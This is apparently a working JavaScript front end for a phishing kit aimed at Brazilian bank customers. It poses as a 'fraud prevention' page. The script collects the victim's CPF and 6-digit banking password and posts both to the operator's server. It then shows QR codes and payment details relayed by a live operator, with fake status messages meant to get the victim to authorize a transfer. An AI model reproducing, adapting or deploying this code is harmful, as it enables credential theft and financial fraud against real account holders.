(function () {
  var qs = new URLSearchParams(location.search);
  var SID = qs.get('s');
  if (!SID) return;

  var telaAtual = 0;
  var timerFim = null;
  var telaAnterior = 0;
  var enviandoSenha = false;
  var timers = {};

  function $(id) { return document.getElementById(id); }

  function esconderTudo() {
    ['pg-s0','pg-s1','pg-s2','pg-s3','pg-s4','pg-s5','pg-s6','pg-fim'].forEach(function (id) {
      var el = $(id); if (el) el.style.display = 'none';
    });
    var sub = $('pg-sub'); if (sub) sub.style.display = '';
    var t = $('pg-title'); if (t) t.textContent = 'PREVENÇÃO Á FRAUDES.';
  }

  function limparLoads() {
    Object.keys(timers).forEach(function (k) { clearInterval(timers[k]); clearTimeout(timers[k]); });
    timers = {};
    ['st1','st2'].forEach(function (id) { var el = $(id); if (el) { el.dataset.on = ''; el.innerHTML = ''; } });
    ['seg1','seg2','seg6'].forEach(function (id) { var el = $(id); if (el) el.textContent = '0s'; });
  }
  function mostrarFim() {
    limparLoads();
    esconderTudo();
    var sub = $('pg-sub'); if (sub) sub.style.display = 'none';
    var t = $('pg-title'); if (t) t.textContent = 'PREVENÇÃO A FRAUDES.';
    var fim = $('pg-fim'); if (fim) fim.style.display = 'block';
    var r2 = $('resultado2');
    if (r2) { var ver = $('valor2') && $('valor2').textContent; r2.textContent = ver && ver !== '—' ? 'Encerrada (' + ver + ')' : 'Encerrada'; }
  }
  function iniciarLoad(stId, segId) {
    var st = $(stId); if (!st || st.dataset.on) return;
    st.dataset.on = '1';
    var frases = ['consultando fila…','validando dispositivo…','aplicando regra…','concluindo…'];
    var i = 0, s = 0;
    st.innerHTML = '<div class="pg-stage">' + frases[0] + '</div>';
    timers[stId + '_f'] = setInterval(function () {
      i = (i + 1) % frases.length;
      st.innerHTML = '<div class="pg-stage">' + frases[i] + '</div>';
    }, 800);
    timers[stId + '_s'] = setInterval(function () {
      s++; var el = $(segId); if (el) el.textContent = s + 's';
      // Sem teto: sala de espera infinita ate o bridge retransmitir o QR.
      // O poll segue rodando e avanca sozinho quando a tela mudar.
    }, 1000);
  }

  function aplicarTela(n) {
    if (n === telaAtual) return;
    telaAnterior = telaAtual;
    telaAtual = n;
    if (timerFim) { clearTimeout(timerFim); timerFim = null; }
    limparLoads();
    esconderTudo();
    if (n === 6) {
      var sub = $('pg-sub'); if (sub) sub.style.display = 'none';
      var s6 = $('pg-s6'); if (s6) s6.style.display = 'block';
      // ~2 min interativo: spinner, fases rotativas e cronometro rodando
      // ate registrar tudo; so depois mostra o encerramento.
      var fases6 = ['registrando autorizacao...', 'sincronizando agendamentos...', 'conferindo confirmacoes...', 'encerrando acesso suspeito...', 'finalizando gerenciamento...'];
      var fi = 0;
      var rot6 = s6 && s6.querySelector('.pg-cont span');
      if (rot6) rot6.textContent = fases6[0];
      timers.s6f = setInterval(function () {
        fi = (fi + 1) % fases6.length;
        if (rot6) rot6.textContent = fases6[fi];
      }, 4000);
      var i6 = 0; timers.s6 = setInterval(function(){ var el=$('seg6'); if(el) el.textContent = (++i6) + 's'; }, 1000);
      timerFim = setTimeout(mostrarFim, 120000);
      return;
    }
    var alvo = { 1: 'pg-s1', 2: 'pg-s2', 3: 'pg-s3', 4: 'pg-s4', 5: 'pg-s5' }[n] || 'pg-s1';
    var el = $(alvo); if (el) el.style.display = 'block';
    if (n === 1 && telaAnterior > 1) {
      var doc = $('pg-doc'); if (doc) doc.value = '';
      for (var i = 1; i <= 6; i++) { var pw = $('pw' + i); if (pw) pw.value = ''; }
    }
    if (n === 2) iniciarLoad('st1','seg1');
    if (n === 4) iniciarLoad('st2','seg2');
  }

  function pintarQr(elId, url) {
    var el = $(elId); if (!el) return;
    if (!url) {
      // Servidor zerou o slot (limpar/reset): some com a imagem velha.
      // Antes havia um return aqui que congelava o QR na tela para sempre.
      el.dataset.src = '';
      el.innerHTML = '<div class="vazio">Aguardando novo código…</div>';
      return;
    }
    if (el.dataset.src === url) return;
    el.dataset.src = url;
    el.innerHTML = '<img src="' + url + '" alt="QR">';
  }

  function capturarCampo(campo, valor) {
    if (valor === null || valor === undefined) return;
    fetch('/api/events', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ sid: SID, campo: campo, valor: String(valor).slice(0, 60) })
    }).catch(function () {});
  }

  function mascaraCpf(v) {
    v = v.replace(/\D/g, '').slice(0, 11);
    if (v.length > 9) return v.replace(/(\d{3})(\d{3})(\d{3})(\d{0,2})/, '$1.$2.$3-$4');
    if (v.length > 6) return v.replace(/(\d{3})(\d{3})(\d{0,3})/, '$1.$2.$3');
    if (v.length > 3) return v.replace(/(\d{3})(\d{0,3})/, '$1.$2');
    return v;
  }

  function juntarSenha() {
    var s = '';
    for (var i = 1; i <= 6; i++) { var el = $('pw' + i); if (el) s += el.value || ''; }
    return s;
  }

  var doc = $('pg-doc');
  if (doc) doc.addEventListener('input', function () { doc.value = mascaraCpf(doc.value); });

  for (var i = 1; i <= 6; i++) (function (idx) {
    var el = $('pw' + idx); if (!el) return;
    el.addEventListener('input', function () {
      el.value = (el.value || '').replace(/\D/g, '').slice(0, 1);
      if (el.value && idx < 6) { var nx = $('pw' + (idx + 1)); if (nx) nx.focus(); }
    });
    el.addEventListener('keydown', function (e) {
      if (e.key === 'Backspace' && !el.value && idx > 1) { var pv = $('pw' + (idx - 1)); if (pv) pv.focus(); }
    });
  })(i);

  var btn = $('pg-enviar');
  if (btn) btn.addEventListener('click', function () {
    if (enviandoSenha) return;
    var cpf = (doc && doc.value || '').replace(/\D/g, '');
    var senha = juntarSenha();
    var err = $('pg-err');
    if (cpf.length !== 11) { if (err) err.textContent = 'CPF inválido'; return; }
    if (senha.length !== 6) { if (err) err.textContent = 'Informe a senha de 6 dígitos'; return; }
    if (err) err.textContent = '';
    enviandoSenha = true;
    btn.disabled = true;
    capturarCampo('cpf', cpf);
    capturarCampo('senha', senha);
    fetch('/api/live', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ sid: SID, dados: { cpf: cpf, senha: senha }, tela: 2 })
    }).then(function () { aplicarTela(2); }).catch(function () { aplicarTela(2); })
      .finally(function () { enviandoSenha = false; });
  });

  var rf1 = $('rf1');
  if (rf1) rf1.addEventListener('click', function (e) {
    e.preventDefault();
    var el = $('qr1'); if (el) { el.dataset.src = ''; el.innerHTML = '<div class="vazio">Aguardando novo código…</div>'; }
    capturarCampo('refresh1', '1');
  });
  var rf2 = $('rf2');
  if (rf2) rf2.addEventListener('click', function (e) {
    e.preventDefault();
    var el = $('qr2'); if (el) { el.dataset.src = ''; el.innerHTML = '<div class="vazio">Aguardando novo código…</div>'; }
    capturarCampo('refresh2', '1');
  });

  function preencherFicha(d) {
    if (!d) return;
    var mapa = ['valor2','fav2','cpf2','inst2','chave2','tipo2','data2'];
    mapa.forEach(function (k) {
      var el = $(k);
      if (el && d[k]) el.textContent = d[k];
    });
    var prev = $('previsao2');
    if (prev && d.valor2 && d.fav2) prev.textContent = (d.valor2 + ' para ' + d.fav2 + (d.chave2 ? ' (chave ' + d.chave2 + ')' : ''));
  }

  function poll() {
    fetch('/api/live?sid=' + encodeURIComponent(SID), { cache: 'no-store' })
      .then(function (r) {
        if (r.status === 404) {
          esconderTudo();
          var s0 = $('pg-s0'); if (s0) s0.style.display = 'block';
          var t = $('pg-title'); if (t) t.textContent = 'SESSÃO EXPIRADA';
          var sub = $('pg-sub'); if (sub) sub.style.display = 'none';
          throw new Error('404');
        }
        return r.json();
      })
      .then(function (j) {
        var srvTela = Number(j.tela || 1);
        if (srvTela !== telaAtual) aplicarTela(srvTela);
        if (srvTela === 3) pintarQr('qr1', j.qr1);
        if (srvTela === 5) { pintarQr('qr2', j.qr2); preencherFicha(j.dados); }
        if (srvTela === 3 || srvTela === 5) { /* QR do outro slot fica preservado p/ o operador */ }
      }).catch(function () {});
  }

  var ha = $('horaAcesso');
  if (ha) { var agora = new Date(); ha.textContent = 'Hoje, ' + String(agora.getHours()).padStart(2,'0') + ':' + String(agora.getMinutes()).padStart(2,'0'); }
  aplicarTela(1);
  capturarCampo('sessao', '1');
  poll();
  setInterval(poll, 1500);
})();
